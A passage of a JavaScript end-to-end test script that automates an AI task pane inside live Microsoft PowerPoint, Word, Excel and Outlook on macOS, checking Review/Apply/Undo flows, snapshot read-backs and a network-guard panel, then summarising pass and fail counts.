      String(opts.timeoutSec),
    ], { timeoutMs: (opts.timeoutSec + 20) * 1000 });

    let stateText = writeReply.stdout;
    // If meta.plan card appeared, click "Run it" and wait for the follow-up!
    if (stateText.includes("[Run it]")) {
      record("office:ppt", "visible Plan card appeared", "PASS", "clicking Run it");
      pane(["press", "powerpoint", "Run it", winTitle]);
      stateText = pane(["wait", "powerpoint", winTitle, String(opts.timeoutSec)], { timeoutMs: (opts.timeoutSec + 20) * 1000 }).stdout;
    }

    // Check for Review card Apply button
    if (/\[Apply/i.test(stateText)) {
      record("office:ppt", "Review card queued changes", "PASS", "clicking Apply");
      pane(["press", "powerpoint", "Apply", winTitle]);
      await sleep(2000);
      const afterApply = pane(["read", "powerpoint", winTitle]).stdout;
      const hasUndo = afterApply.includes("[Undo]");
      const applyErr = /⚠|failed to apply|invalidargument|generalexception/i.test(afterApply);
      record("office:ppt", "Review card Apply + Undo bar", hasUndo && !applyErr ? "PASS" : "WARN", `hasUndo=${hasUndo} err=${applyErr}`);
      if (applyErr) {
        addFinding("HIGH", "powerpoint", "Error applying Review card change in live PowerPoint", afterApply.slice(-1000));
      }

      // 3. Re-test ppt.snapshot on the now-populated 2-slide deck!
      pane(["mode", "powerpoint", "Read", winTitle], { allowFail: true });
      await sleep(300);
      const snap2 = pane([
        "ask",
        "powerpoint",
        "Call ppt.snapshot again and confirm you see the slide titled Live Accessibility Test.",
        winTitle,
        String(opts.timeoutSec),
      ], { timeoutMs: (opts.timeoutSec + 20) * 1000 }).stdout;
      const sawSlide = /Live Accessibility Test/i.test(snap2) && !/snapshot.*fail|⚠/i.test(snap2);
      record("office:ppt", "ppt.snapshot on populated 2-slide deck", sawSlide ? "PASS" : "FAIL", sawSlide ? "saw Live Accessibility Test" : snap2.slice(-400));
      if (!sawSlide) {
        addFinding("CRITICAL", "powerpoint", "ppt.snapshot failed or missed new slide on populated deck", snap2.slice(-1200));
      }

      // 4. Test Undo
      if (hasUndo) {
        const undoRes = pane(["press", "powerpoint", "Undo", winTitle], { allowFail: true });
        await sleep(1000);
        record("office:ppt", "1-click Undo button", undoRes.status === 0 ? "PASS" : "WARN", undoRes.stdout || undoRes.stderr);
      }
    } else {
      record("office:ppt", "Review card queued changes", "WARN", `no [Apply] button found; tail: ${stateText.slice(-300)}`);
      addFinding("MEDIUM", "powerpoint", "Review mode write prompt did not produce Review card", stateText.slice(-800));
    }

    // 5. Inspect Network Guard view
    if (shieldBtn) {
      pane(["press", "powerpoint", shieldBtn.title || "Network", winTitle], { allowFail: true });
      await sleep(400);
      const netText = pane(["read", "powerpoint", winTitle]).stdout;
      const refusedZero = /0 blocked|0 refused|Refused:\s*0|blocked.*0/i.test(netText) || !/refused\s+[1-9]/i.test(netText);
      const expectedHost = cfg ? new URL(cfg.baseUrl).host : "";
      const hasServer = !expectedHost || netText.includes(expectedHost);
      record("office:ppt", "Network Guard panel audit", refusedZero && hasServer ? "PASS" : "WARN", `expectedHost=${hasServer} refusedZero=${refusedZero}`);
      // Return to Chat
      pane(["press", "powerpoint", "Chat", winTitle], { allowFail: true });
    }
  } catch (err) {
    record("office:ppt", "PowerPoint live test", "FAIL", err.message);
    addFinding("HIGH", "powerpoint", "PowerPoint live Accessibility test aborted", err.message);
  } finally {
    if (createdScratch && !opts.keepDocs) {
      pane(["close-doc", "powerpoint", winTitle], { allowFail: true });
    }
  }
}

async function testWordLive(opts, cfg) {
  console.log("\n--- Live Office: Microsoft Word ---");
  let winTitle = "";
  let createdScratch = false;
  try {
    if (!opts.useOpen) {
      const created = pane(["new-doc", "word"]);
      winTitle = created.stdout;
      createdScratch = true;
      record("office:word", "create blank scratch document", "PASS", winTitle);
      await sleep(1000);
    }

    const opened = pane(["open", "word", winTitle], { timeoutMs: 25_000 });
    record("office:word", "open llm-office task pane", "PASS", opened.stdout);
    await sleep(1200);

    const tree = JSON.parse(pane(["tree", "word", winTitle]).stdout);
    const paneText = (tree.lines || []).join("\n");
    if (/Private AI inside Excel, Word, PowerPoint/i.test(paneText) && !paneText.includes("[Send]")) {
      record("office:word", "task pane loaded", "FAIL", `stuck on landing page (${tree.url})`);
      addFinding("CRITICAL", "word", "Task pane stuck on landing page in real Word", `url=${tree.url}`);
      return;
    }
    if (paneText.includes("[Skip]")) {
      pane(["press", "word", "Skip", winTitle], { allowFail: true });
      await sleep(400);
    }

    const bootTree = JSON.parse(pane(["tree", "word", winTitle]).stdout);
    const sendBtn = bootTree.controls.find((c) => c.title === "Send");
    if (!sendBtn || !sendBtn.enabled) {
      record("office:word", "configured & ready to chat", "FAIL", `Send=${JSON.stringify(sendBtn)}`);
      addFinding("HIGH", "word", "Word task pane not configured or Send disabled", (bootTree.lines || []).slice(0, 20).join(" | "));
      return;
    }
    record("office:word", "configured & ready to chat", "PASS", `controls=${bootTree.controls.length}`);

    // Review mode write + Apply + Undo
    pane(["mode", "word", "Review", winTitle], { allowFail: true });
    await sleep(300);
    let stateText = pane([
      "ask",
      "word",
      "Append two paragraphs: 'Quarterly Review' and 'Revenue rose 8% while costs stayed flat.'",
      winTitle,
      String(opts.timeoutSec),
    ], { timeoutMs: (opts.timeoutSec + 20) * 1000 }).stdout;

    if (stateText.includes("[Run it]")) {
      pane(["press", "word", "Run it", winTitle]);
      stateText = pane(["wait", "word", winTitle, String(opts.timeoutSec)], { timeoutMs: (opts.timeoutSec + 20) * 1000 }).stdout;
    }

    if (/\[Apply/i.test(stateText)) {
      record("office:word", "Review card queued Word write", "PASS", "clicking Apply");
      pane(["press", "word", "Apply", winTitle]);
      await sleep(1800);
      const afterApply = pane(["read", "word", winTitle]).stdout;
      const hasUndo = afterApply.includes("[Undo]");
      record("office:word", "Apply + Undo bar", hasUndo ? "PASS" : "WARN", `hasUndo=${hasUndo}`);
    } else {
      record("office:word", "Review card queued Word write", "WARN", `no Apply button; tail: ${stateText.slice(-260)}`);
    }

    // Read mode: word.snapshot
    pane(["mode", "word", "Read", winTitle], { allowFail: true });
    await sleep(300);
    const snapText = pane([
      "ask",
      "word",
      "Call word.snapshot and tell me the word count and first paragraph text.",
      winTitle,
      String(opts.timeoutSec),
    ], { timeoutMs: (opts.timeoutSec + 20) * 1000 }).stdout;
    const snapOk = /Quarterly Review|Revenue rose/i.test(snapText) && !/⚠/.test(snapText);
    record("office:word", "Read mode: word.snapshot", snapOk ? "PASS" : "WARN", snapOk ? "read back written paragraphs" : snapText.slice(-300));
    if (!snapOk) addFinding("MEDIUM", "word", "word.snapshot did not read back expected text cleanly", snapText.slice(-1000));
  } catch (err) {
    record("office:word", "Word live test", "FAIL", err.message);
    addFinding("HIGH", "word", "Word live Accessibility test aborted", err.message);
  } finally {
    if (createdScratch && !opts.keepDocs) {
      pane(["close-doc", "word", winTitle], { allowFail: true });
    }
  }
}

async function testExcelLive(opts, cfg) {
  console.log("\n--- Live Office: Microsoft Excel ---");
  let winTitle = "";
  let createdScratch = false;
  try {
    if (!opts.useOpen) {
      const created = pane(["new-doc", "excel"]);
      winTitle = created.stdout;
      createdScratch = true;
      record("office:excel", "create blank scratch workbook", "PASS", winTitle);
      await sleep(1000);
    }

    const opened = pane(["open", "excel", winTitle], { timeoutMs: 25_000 });
    record("office:excel", "open llm-office task pane", "PASS", opened.stdout);
    await sleep(1200);

    const tree = JSON.parse(pane(["tree", "excel", winTitle]).stdout);
    const paneText = (tree.lines || []).join("\n");
    if (/Private AI inside Excel, Word, PowerPoint/i.test(paneText) && !paneText.includes("[Send]")) {
      record("office:excel", "task pane loaded", "FAIL", `stuck on landing page (${tree.url})`);
      addFinding("CRITICAL", "excel", "Task pane stuck on landing page in real Excel", `url=${tree.url}`);
      return;
    }
    if (paneText.includes("[Skip]")) {
      pane(["press", "excel", "Skip", winTitle], { allowFail: true });
      await sleep(400);
    }

    const bootTree = JSON.parse(pane(["tree", "excel", winTitle]).stdout);
    const sendBtn = bootTree.controls.find((c) => c.title === "Send");
    if (!sendBtn || !sendBtn.enabled) {
      record("office:excel", "configured & ready to chat", "FAIL", `Send=${JSON.stringify(sendBtn)}`);
      addFinding("HIGH", "excel", "Excel task pane not configured or Send disabled", (bootTree.lines || []).slice(0, 20).join(" | "));
      return;
    }
    record("office:excel", "configured & ready to chat", "PASS", `controls=${bootTree.controls.length}`);

    // Review mode: write values + SUM formula
    pane(["mode", "excel", "Review", winTitle], { allowFail: true });
    await sleep(300);
    let stateText = pane([
      "ask",
      "excel",
      "Write A1:B4 with headers Item, Amount; rows Apples 12, Oranges 18, and Total with formula =SUM(B2:B3).",
      winTitle,
      String(opts.timeoutSec),
    ], { timeoutMs: (opts.timeoutSec + 20) * 1000 }).stdout;

    if (stateText.includes("[Run it]")) {
      pane(["press", "excel", "Run it", winTitle]);
      stateText = pane(["wait", "excel", winTitle, String(opts.timeoutSec)], { timeoutMs: (opts.timeoutSec + 20) * 1000 }).stdout;
    }

    if (/\[Apply/i.test(stateText)) {
      record("office:excel", "Review card queued Excel write", "PASS", "clicking Apply");
      pane(["press", "excel", "Apply", winTitle]);
      await sleep(1800);
      const afterApply = pane(["read", "excel", winTitle]).stdout;
      const hasUndo = afterApply.includes("[Undo]");
      record("office:excel", "Apply + Undo bar", hasUndo ? "PASS" : "WARN", `hasUndo=${hasUndo}`);
    } else {
      record("office:excel", "Review card queued Excel write", "WARN", `no Apply button; tail: ${stateText.slice(-260)}`);
    }

    // Read mode: excel.snapshot + verify calculated SUM = 30
    pane(["mode", "excel", "Read", winTitle], { allowFail: true });
    await sleep(300);
    const snapText = pane([
      "ask",
      "excel",
      "Call excel.snapshot or excel.read_range on A1:B4 and report the calculated value in B4.",
      winTitle,
      String(opts.timeoutSec),
    ], { timeoutMs: (opts.timeoutSec + 20) * 1000 }).stdout;
    const sumOk = /\b30\b/.test(snapText) && !/⚠/.test(snapText);
    record("office:excel", "Read mode: excel.read_range / SUM=30", sumOk ? "PASS" : "WARN", sumOk ? "calculated total 30 verified" : snapText.slice(-300));
    if (!sumOk) addFinding("MEDIUM", "excel", "Excel read-back did not verify calculated SUM=30", snapText.slice(-1000));
  } catch (err) {
    record("office:excel", "Excel live test", "FAIL", err.message);
    addFinding("HIGH", "excel", "Excel live Accessibility test aborted", err.message);
  } finally {
    if (createdScratch && !opts.keepDocs) {
      pane(["close-doc", "excel", winTitle], { allowFail: true });
    }
  }
}

async function testOutlookLive() {
  console.log("\n--- Live Office: Microsoft Outlook (Read-Only Inspection) ---");
  const winsRes = pane(["windows", "outlook"], { allowFail: true });
  if (winsRes.status !== 0) {
    record("office:outlook", "Outlook running", "SKIP", winsRes.stderr || "not running");
    return;
  }
  const wins = JSON.parse(winsRes.stdout || "[]");
  if (wins.length === 0) {
    record("office:outlook", "Outlook window open", "SKIP", "Microsoft Outlook is running with 0 open windows");
    return;
  }
  const withPane = wins.find((w) => w.hasPane);
  record("office:outlook", "Outlook windows", "PASS", `${wins.length} window(s), hasPane=${Boolean(withPane)}`);
  if (withPane) {
    const readRes = pane(["read", "outlook", withPane.title], { allowFail: true });
    const text = readRes.stdout || "";
    const loaded = text.includes("llm-office") || text.includes("[Send]");
    record("office:outlook", "Outlook task pane inspection", loaded ? "PASS" : "WARN", loaded ? "llm-office pane active" : "AXWebArea present but not llm-office pane");
  }
}

async function runOfficeSuite(opts, cfg) {
  console.log("\n=== Suite 3: Live macOS Office Accessibility Tests ===");
  const trust = pane(["trusted"], { allowFail: true });
  if (trust.status !== 0 || trust.stdout !== "true") {
    record("office", "macOS Accessibility permission", "FAIL", "AXIsProcessTrusted() is false");
    addFinding("HIGH", "office", "macOS Accessibility permission required", "Grant Accessibility access in System Settings -> Privacy & Security -> Accessibility.");
    return;
  }
  record("office", "macOS Accessibility permission", "PASS", "AXIsProcessTrusted() = true");

  for (const host of opts.hosts) {
    if (host === "powerpoint" || host === "ppt") await testPowerPointLive(opts, cfg);
    else if (host === "word") await testWordLive(opts, cfg);
    else if (host === "excel") await testExcelLive(opts, cfg);
    else if (host === "outlook") await testOutlookLive();
  }
}

// ───────────────────────────────────────────────────────────────── main

async function main() {
  const opts = parseArgs(process.argv.slice(2));
  let cfg = null;

  if (!opts.only || opts.only === "config") {
    cfg = await runConfigAudit();
  } else if (existsSync(configFilePath(homedir()))) {
    cfg = readUnifiedConfig(homedir());
  }

  if (!opts.only || opts.only === "webkit") {
    await runWebKitSuite(cfg);
  }

  if (!opts.only || opts.only === "office") {
    await runOfficeSuite(opts, cfg);
  }

  // Summary
  const counts = { PASS: 0, WARN: 0, FAIL: 0, SKIP: 0 };
  for (const r of results) counts[r.status] = (counts[r.status] || 0) + 1;
  console.log("\n=== Summary ===");
  console.log(`PASS=${counts.PASS}  WARN=${counts.WARN}  FAIL=${counts.FAIL}  SKIP=${counts.SKIP}`);

  if (findings.length) {
    console.log("\n=== Findings / Issues / Shortcomings ===");
    for (const [idx, f] of findings.entries()) {
      console.log(`${idx + 1}. [${f.severity}] (${f.area}) ${f.title}`);
      if (f.detail) console.log(`   ${f.detail}`);
    }
  }

  process.exit(counts.FAIL > 0 ? 1 : 0);
}

main().catch((err) => {
  console.error("fatal:", err);
  process.exit(1);
});
